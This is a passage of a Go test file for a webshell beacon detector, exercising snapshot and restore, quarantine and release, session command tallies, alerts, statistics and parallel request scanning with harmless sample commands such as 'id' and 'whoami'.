	if view, ok := fresh.File("f2"); !ok || view != (impl.FileView{
		Path: "f2", Digest: "h2", Verdict: impl.VerdictMalicious, Quarantined: true, Scans: 1, Sessions: 1, Revision: 8,
	}) {
		t.Fatalf("File(f2) after restore = %+v/%v, want the quarantine state", view, ok)
	}
	wantBeaconStrings(t, "Sessions() after restore", fresh.Sessions(), []string{"s1"})
	if view, ok := fresh.Session("s1"); !ok || view != (impl.SessionView{
		Session: "s1", Path: "f2", Digest: "h2", Commands: 2, Verdict: impl.VerdictClean, Revision: 8,
	}) {
		t.Fatalf("Session(s1) after restore = %+v/%v, want the closed session", view, ok)
	}
	if got := fresh.Alerts(); !slices.Equal(got, []impl.AlertView{{Path: "f2", Digest: "h9", Verdict: impl.VerdictMalicious}}) {
		t.Fatalf("Alerts() after restore = %+v, want the scan alert", got)
	}
	wantBeaconStrings(t, "QuarantinedFiles() after restore", fresh.QuarantinedFiles(), []string{"f2"})
	if got := fresh.Summary(); got != (impl.Summary{Files: 2, Quarantined: 1, Sessions: 1, Alerts: 1, Commands: 2, Revision: 8}) {
		t.Fatalf("Summary() after restore = %+v, want the snapshot shape", got)
	}
	stats := fresh.Stats()
	if stats.Registered != 2 || stats.Scans != 2 || stats.SessionStarts != 1 || stats.Commands != 2 ||
		stats.Quarantines != 1 || stats.Restores != 1 || stats.Alerts != 1 || stats.Files != 2 ||
		stats.Quarantined != 1 || stats.Sessions != 1 || stats.CommandRows != 2 || stats.Revision != 8 {
		t.Fatalf("Stats() after restore = %+v, want the snapshot counters plus one restore", stats)
	}
	registerFile(t, fresh, "f3", "h3", 8192)
	next := scanFile(t, fresh, "f3", "h3")
	next.Scanned = 0
	if next != (impl.ScanReceipt{Path: "f3", Digest: "h3", Verdict: impl.VerdictClean, Revision: 10}) {
		t.Fatalf("ScanFile(f3) after restore = %+v, want the new file to scan clean", next)
	}
	if err := fresh.Validate(); err != nil {
		t.Fatalf("Validate(): %v", err)
	}
}

func TestCheckpointAfterReleaseKeepsDetector(t *testing.T) {
	source := newBeaconDetector(t)
	registerFile(t, source, "f1", "h1", 1024)
	scanFile(t, source, "f1", "h9")
	startSession(t, source, "s1", "f1")
	recordCommand(t, source, "s1", "id")
	recordCommand(t, source, "s1", "uname -a")
	quarantineFile(t, source, "f1")
	first, err := source.Snapshot()
	if err != nil {
		t.Fatalf("Snapshot: %v", err)
	}
	middle := impl.NewWebshellBeaconDetector(testBeaconConfig())
	if err := middle.Restore(first); err != nil {
		t.Fatalf("Restore into the middle detector: %v", err)
	}
	releaseFile(t, middle, "f1")
	second, err := middle.Snapshot()
	if err != nil {
		t.Fatalf("Snapshot after release: %v", err)
	}
	fresh := impl.NewWebshellBeaconDetector(testBeaconConfig())
	if err := fresh.Restore(second); err != nil {
		t.Fatalf("Restore into the fresh detector: %v", err)
	}
	wantBeaconStrings(t, "QuarantinedFiles() after the second restore", fresh.QuarantinedFiles(), nil)
	wantBeaconStrings(t, "Sessions() after the second restore", fresh.Sessions(), nil)
	if got := fresh.Alerts(); len(got) != 0 {
		t.Fatalf("Alerts() after the second restore = %+v, want none", got)
	}
	if view, ok := fresh.File("f1"); !ok || view != (impl.FileView{
		Path: "f1", Digest: "h1", Verdict: impl.VerdictClean, Scans: 1, Revision: 7,
	}) {
		t.Fatalf("File(f1) after the second restore = %+v/%v, want the released file", view, ok)
	}
	if got := fresh.Summary(); got != (impl.Summary{Files: 1, Revision: 7}) {
		t.Fatalf("Summary() after the second restore = %+v, want one released file", got)
	}
	if got := fresh.Stats().Restores; got != 2 {
		t.Fatalf("Stats().Restores = %d, want two restores", got)
	}
	if got := fresh.Stats().Releases; got != 1 {
		t.Fatalf("Stats().Releases = %d, want one release", got)
	}
	startSession(t, fresh, "s2", "f1")
	recordCommand(t, fresh, "s2", "id")
	next := recordCommand(t, fresh, "s2", "whoami")
	next.Scanned = 0
	if next != (impl.CommandReceipt{Session: "s2", Path: "f1", Commands: 2, Verdict: impl.VerdictClean, Revision: 10}) {
		t.Fatalf("RecordCommand(s2, whoami) = %+v, want a fresh tally under the released file", next)
	}
	if err := fresh.Validate(); err != nil {
		t.Fatalf("Validate(): %v", err)
	}
}

func TestParallelRequestsOnDistinctPaths(t *testing.T) {
	detector := newBeaconDetector(t)
	paths := []string{"p0", "p1", "p2", "p3", "p4", "p5"}
	for _, path := range paths {
		registerFile(t, detector, path, "h-"+path, 1024)
	}
	var wg sync.WaitGroup
	failures := make(chan error, len(paths))
	for _, path := range paths {
		wg.Add(1)
		go func(path string) {
			defer wg.Done()
			if _, err := detector.ScanRequest(impl.RequestSample{Path: path, Command: "GET /index", Peer: "198.51.100.7"}); err != nil {
				failures <- err
			}
		}(path)
	}
	wg.Wait()
	close(failures)
	for err := range failures {
		t.Fatalf("ScanRequest: %v", err)
	}
	for _, path := range paths {
		view, ok := detector.File(path)
		if !ok || view.Verdict != impl.VerdictClean || view.Quarantined || view.Sessions != 0 {
			t.Fatalf("File(%s) = %+v/%v, want a clean request path", path, view, ok)
		}
	}
	stats := detector.Stats()
	if stats.Registered != 6 || stats.Requests != 6 || stats.Files != 6 || stats.Rejected != 0 || stats.Revision != 6 {
		t.Fatalf("Stats() = %+v, want six parallel requests over distinct paths", stats)
	}
	if err := detector.Validate(); err != nil {
		t.Fatalf("Validate(): %v", err)
	}
}
